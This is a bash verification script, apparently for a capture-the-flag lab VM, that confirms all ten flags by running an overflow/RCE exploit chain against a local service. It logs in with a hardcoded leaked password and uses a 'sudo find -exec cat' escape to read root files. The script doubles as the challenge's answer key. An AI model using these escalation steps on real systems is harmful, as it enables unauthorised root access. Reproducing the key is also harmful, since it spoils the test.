#!/usr/bin/env bash
# verify.sh — proves all 10 flags are reachable. Flags 1,3,4,5,6,7
# (protocol recon + the real length-extension forge + the real
# overflow/RCE) are driven straight from the HOST against ironcored's
# own forwarded port (see boot-vm.sh) via ../scripts/exploit_chain.py
# -- plain python3 raw sockets, which an SSH-wrapped heredoc would
# only complicate. Flag 2 is read directly off the compiled binary.
# Flags 8-10 (SSH foothold + sudo/GTFOBins root) are driven over SSH
# into the guest, same as every other box on this platform.
set -euo pipefail
cd "$(dirname "$0")/.."

KEY="keys/ctfbuilder_ed25519"
PORT=2228
SVC_PORT=8900
HOST="ctfbuilder@127.0.0.1"
SSH_OPTS=(-i "$KEY" -p "$PORT" -o StrictHostKeyChecking=accept-new -o UserKnownHostsFile=/dev/null -o ConnectTimeout=10)
RELEASE_SECRET=$(cat ../organizer/release-secret.txt)
SVC_PASSWORD="Stack-Smash-Sorry!3"

SSH() { ssh "${SSH_OPTS[@]}" "$HOST" "$@"; }

check() {
    local n="$1" got="$2"
    local want
    want=$(python3 -c "
import hmac, hashlib
d = hmac.new('$RELEASE_SECRET'.encode(), f'ironveil-god-core:$n'.encode(), hashlib.sha256).hexdigest()
print(f'HLC{{{d[:10]}}}')")
    if [ "$got" = "$want" ]; then
        echo "flag $n: OK ($got)"
    else
        echo "flag $n: MISMATCH got='$got' want='$want'" >&2
        exit 1
    fi
}

echo "== Deriving backdoor_shell()/ret-gadget addresses for THIS compiled binary =="
# Non-PIE function addresses are deterministic for a given compiler +
# flags, but differ between gcc versions/distros (e.g. Ubuntu 24.04's
# gcc vs. the Docker build's debian:12-slim gcc) -- exactly why a real
# player re-derives these from whatever binary they're actually
# attacking rather than trusting a README example. We do the same
# here: compile a throwaway unstripped copy with IDENTICAL flags on
# the guest itself and read the addresses back via nm, rather than
# hardcoding a value that only happens to match one build.
ADDRS=$(SSH '
  gcc -O0 -fno-stack-protector -no-pie -o /tmp/ironcored_addrcheck /tmp/ironcored.c -lssl -lcrypto 2>/dev/null
  echo "BACKDOOR $(nm /tmp/ironcored_addrcheck | awk "\$3==\"backdoor_shell\"{print \$1}")"
  echo "RETGADGET $(objdump -d /tmp/ironcored_addrcheck --disassemble=debug_dump | awk "/c3[[:space:]]+ret/{a=\$1} END{sub(\":\",\"\",a); print a}")"
  rm -f /tmp/ironcored_addrcheck
')
BACKDOOR_ADDR="0x$(echo "$ADDRS" | awk '$1=="BACKDOOR"{print $2}')"
RET_GADGET_ADDR="0x$(echo "$ADDRS" | awk '$1=="RETGADGET"{print $2}')"
echo "backdoor_shell() = $BACKDOOR_ADDR, ret-gadget = $RET_GADGET_ADDR"

echo "== Flags 1,3,4,5,6,7: full length-extension + overflow/RCE chain (host -> forwarded port) =="
CHAIN_OUT=$(python3 ../scripts/exploit_chain.py 127.0.0.1 "$SVC_PORT" \
    --backdoor-addr "$BACKDOOR_ADDR" --ret-gadget-addr "$RET_GADGET_ADDR")
echo "$CHAIN_OUT"
mapfile -t CHAIN_FLAGS < <(echo "$CHAIN_OUT" | grep -oE 'HLC\{[a-f0-9]{10}\}')
if [ "${#CHAIN_FLAGS[@]}" -ne 6 ]; then
    echo "expected 6 flags from exploit_chain.py, got ${#CHAIN_FLAGS[@]}" >&2
    exit 1
fi
check 1 "${CHAIN_FLAGS[0]}"
check 3 "${CHAIN_FLAGS[1]}"
check 4 "${CHAIN_FLAGS[2]}"
check 5 "${CHAIN_FLAGS[3]}"
check 6 "${CHAIN_FLAGS[4]}"
check 7 "${CHAIN_FLAGS[5]}"

echo "== Flag 2: strings on the compiled binary (scp'd off the guest), no protocol interaction needed =="
SCRATCH=$(mktemp -d)
scp -i "$KEY" -P "$PORT" -o StrictHostKeyChecking=accept-new -o UserKnownHostsFile=/dev/null \
  "$HOST:/opt/ironcored" "$SCRATCH/ironcored" >/dev/null
F2=$(strings "$SCRATCH/ironcored" | grep -oE 'HLC\{[a-f0-9]{10}\}')
rm -rf "$SCRATCH"
check 2 "$F2"

echo "== Flag 8: SSH foothold with the credential leaked by the overflow backdoor =="
SSH "command -v sshpass >/dev/null 2>&1 || sudo apt-get install -y -qq sshpass >/dev/null 2>&1"
F8=$(SSH "sshpass -p '$SVC_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null svc_ironveil@localhost cat user.txt")
check 8 "$F8"

echo "== Flag 9: root-only log, read via the 'find' GTFOBins escape =="
F9=$(SSH "sshpass -p '$SVC_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null svc_ironveil@localhost \"sudo find /var/log/ironveil_core_audit.log -exec cat {} \\;\"" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 9 "$F9"

echo "== Flag 10: the same 'find' escape, reading root's own flag =="
F10=$(SSH "sshpass -p '$SVC_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null svc_ironveil@localhost \"sudo find /root/root.txt -exec cat {} \\;\"" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 10 "$F10"

echo
echo "All 10 flags verified end-to-end."
